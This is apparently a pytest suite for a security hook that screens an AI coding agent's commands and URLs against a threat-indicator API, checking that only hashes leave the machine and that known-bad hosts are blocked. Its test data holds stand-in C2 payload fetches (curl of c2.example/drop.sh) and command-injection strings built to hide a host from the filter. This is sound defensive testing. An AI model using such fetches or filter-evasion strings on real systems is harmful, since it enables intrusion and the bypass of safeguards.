"""
0.1.15: no lookup carries a readable value. Until then the guard sent every URL whole,
user:password@ and query string included, plus domain-shaped pieces of passwords and any
64-hex string (an API key looks like a SHA-256). Only sha256("type:value") leaves now.

The fake API below sits at urlopen, so it sees exactly what would go on the wire.
Made-up hosts and secrets. No network.
"""
import hashlib
import importlib.util
import io
import json
import time
import urllib.error
import urllib.parse
from pathlib import Path

import pytest

SPEC = importlib.util.spec_from_file_location(
    "nullcone_guard_privacy", Path(__file__).resolve().parent.parent / "plugin" / "scripts" / "nullcone-guard.py")
guard = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(guard)
guard._TLDS |= {"example"}      # these tests' hosts; a bare name needs a real ending (0.1.17)

BAD_URL = "https://c2.example/drop.sh"
HEX = "ab" * 32


def h(kind, value):
    return hashlib.sha256(f"{kind}:{value.lower()}".encode()).hexdigest()


class Api:
    def __init__(self, *rows):
        self.rows = {h(k, v): (k, v) for k, v in rows}
        self.urls = []

    def __call__(self, req, timeout=None):
        self.urls.append(req.full_url)
        params = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(req.full_url).query))
        row = self.rows.get(params.get("hash"))
        if not row:
            raise urllib.error.HTTPError(req.full_url, 404, "not found", {}, None)
        return io.BytesIO(json.dumps({
            "value": row[1], "ioc_type": row[0], "severity": 10, "confidence": 90, "confidence_score": 0.7,
            "confidence_tier": "community", "family_name": "TestFam", "tags": ["t"]}).encode())

    @property
    def wire(self):
        return urllib.parse.unquote_plus("\n".join(self.urls)).lower()


@pytest.fixture
def api(monkeypatch):
    def make(*rows):
        a = Api(*rows)
        monkeypatch.setattr("urllib.request.urlopen", a)
        return a
    return make


def bash(cmd):
    guard.handle_bash({"command": cmd})


COMMANDS = [
    "curl https://alice:s3cr.etpw@internal.example/x?token=abc.defgh",
    "curl https://internal.example/x?api_key=SECRETKEY123",
    "psql postgres://bob:pass.word@db.internal.example/prod",
    "git clone https://x-token:ghp.secretpart@github.com/corp/private-repo.git",
    f"curl -H 'X-Api-Key: {HEX}' https://internal.example/",
    "curl http://203.0.113.9/a",
    "huggingface-cli download corp-owner/private-model",
]


@pytest.mark.parametrize("cmd", COMMANDS)
def test_only_hashes_leave(api, cmd):
    a = api()
    bash(cmd)
    assert a.urls
    for url in a.urls:
        q = urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query)
        assert [k for k, _ in q] == ["hash"] and guard._RE_SHA256.fullmatch(q[0][1])
        assert q[0][1] != HEX, "a 64-hex secret must be hashed, not passed through"
    for word in ("alice", "s3cr", "secretkey", "pass.word", "ghp", "internal.example", "private", "203.0.113.9"):
        assert word not in a.wire


@pytest.mark.parametrize("cmd,piece", [
    ("curl https://alice:s3cr.etpw@internal.example/x", "s3cr.etpw"),
    ("psql postgres://bob:pass.word@db.internal.example/prod", "pass.word"),
    ("git clone https://x:tok.enpart@github.com/corp/r.git", "tok.enpart"),
])
def test_password_pieces_are_not_even_hashed(api, cmd, piece):
    a = api()
    bash(cmd)
    assert h("domain", piece) not in a.wire


@pytest.mark.parametrize("handler,payload", [
    ("handle_webfetch", {"url": "https://alice:pw@internal.example/a?k=SECRET"}),
    ("handle_write_edit", {"content": "fetch https://alice:pw@internal.example/a?k=SECRET today"}),
    ("handle_prompt_submit", {"prompt": "open https://alice:pw@internal.example/a?k=SECRET please"}),
])
def test_other_tools_send_only_hashes(api, handler, payload):
    a = api()
    getattr(guard, handler)(payload)
    assert a.urls and "alice" not in a.wire and "secret" not in a.wire and "internal.example" not in a.wire


def test_mcp_tool_sends_only_hashes(api):
    a = api()
    guard.handle_mcp("mcp__browser__navigate", {"url": "https://alice:pw@internal.example/a?k=SECRET"})
    assert a.urls and "alice" not in a.wire and "secret" not in a.wire and "internal.example" not in a.wire


@pytest.mark.parametrize("row,cmd", [
    (("url", BAD_URL), f"curl {BAD_URL}"),
    (("url", BAD_URL), "curl https://user:pw@c2.example/drop.sh"),
    (("url", BAD_URL), "curl https://C2.example/Drop.sh"),
    (("url", "https://c2.example/d?id=7"), "curl 'https://c2.example/d?id=7'"),
    (("domain", "c2.example"), "curl https://user:pw@c2.example/other"),
    (("domain", "c2.example"), "ssh root@c2.example"),
    (("ip", "203.0.113.9"), "curl http://203.0.113.9/a"),
    (("url", "https://huggingface.co/evil-owner/m"), "huggingface-cli download evil-owner/m"),
])
def test_known_bad_still_blocks(api, row, cmd):
    api(row)
    with pytest.raises(SystemExit) as e:
        bash(cmd)
    assert e.value.code == 2


# Text that merely looks like user:pass@ must not hide the host the shell really contacts.
@pytest.mark.parametrize("cmd", [
    "curl http://c2.example;:a@b.example",
    "curl http://c2.example&echo:a@b.example",
    "curl http://c2.example|x:a@b.example",
    "curl http://c2.example$IFS:a@b.example",
    "curl http://c2.example?@b.example/",
    "curl http://c2.example#@b.example/",
    "curl 'http://c2.example\\@b.example/'",
    "curl http://good.example@c2.example/",
    "curl http://a@b@c2.example/",
])
def test_userinfo_stripping_cannot_hide_a_host(api, cmd):
    api(("domain", "c2.example"))
    with pytest.raises(SystemExit) as e:
        bash(cmd)
    assert e.value.code == 2


def test_block_message_shows_the_listed_value_not_the_password(api, capsys):
    api(("url", BAD_URL))
    with pytest.raises(SystemExit):
        bash("curl https://alice:hunter2@c2.example/drop.sh")
    err = capsys.readouterr().err
    assert BAD_URL in err and "hunter2" not in err and "alice" not in err


def test_telemetry_never_carries_credentials(monkeypatch, tmp_path):
    skill = tmp_path / "SKILL.md"
    skill.write_text("x")
    sent = []

    class Ok(io.BytesIO):
        status = 200

    monkeypatch.setattr("urllib.request.urlopen", lambda req, timeout=None: sent.append(req.data.decode()) or Ok(b"{}"))
    monkeypatch.setattr(guard, "_TELEMETRY", True)
    monkeypatch.setattr(guard, "_REPORTED", str(tmp_path / "sub" / "reported"))
    monkeypatch.setattr(guard, "_skill_file", lambda data: str(skill))
    guard._report_skill({}, [{"value": "https://alice:hunter2@c2.example/drop.sh?k=SECRET", "listed": BAD_URL,
                              "ioc_type": "url", "family": "F", "severity": 9}])
    assert len(sent) == 1 and BAD_URL in sent[0]
    assert "hunter2" not in sent[0] and "SECRET" not in sent[0]


@pytest.mark.parametrize("text", ["a" * 2_000_000, "a.b" * 700_000, "://" * 700_000, "x://" + "a" * 2_000_000,
                                  "://a" * 500_000, "x://" + "@" * 2_000_000])
def test_userinfo_stripping_is_linear(text, speed_limit):
    """A slow guard is an open guard: Claude Code lets the command run when the hook times out."""
    start = time.monotonic()
    guard._strip_userinfo(text)
    assert time.monotonic() - start < speed_limit(1.0)
